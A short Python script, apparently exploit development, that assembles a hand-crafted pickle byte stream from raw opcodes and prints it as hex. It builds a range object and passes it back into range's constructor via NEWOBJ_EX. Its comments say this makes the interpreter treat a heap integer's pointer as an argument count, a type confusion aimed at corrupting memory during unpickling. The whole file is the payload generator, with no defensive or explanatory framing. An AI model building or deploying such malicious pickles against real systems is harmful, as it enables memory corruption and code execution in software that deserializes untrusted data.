import struct, sys
from pk import *
# Build R = range(10**9, 10**9+1) -> real range obj; R->start is a heap int.
out  = PROTO + b'\x02'
out += gpu_global('builtins','range')          # cls for NEWOBJ_EX
# build R
out += gpu_global('builtins','range')
out += BININT + struct.pack('<i', 10**9)
out += BININT + struct.pack('<i', 10**9+1)
out += TUPLE2 + REDUCE                          # R = range(1e9,1e9+1)
out += EMPTY_DICT                               # kwargs
out += NEWOBJ_EX                                # range.tp_new(range, R, {}) -> num_args=R->start (heap ptr)
out += STOP
sys.stdout.write(out.hex())
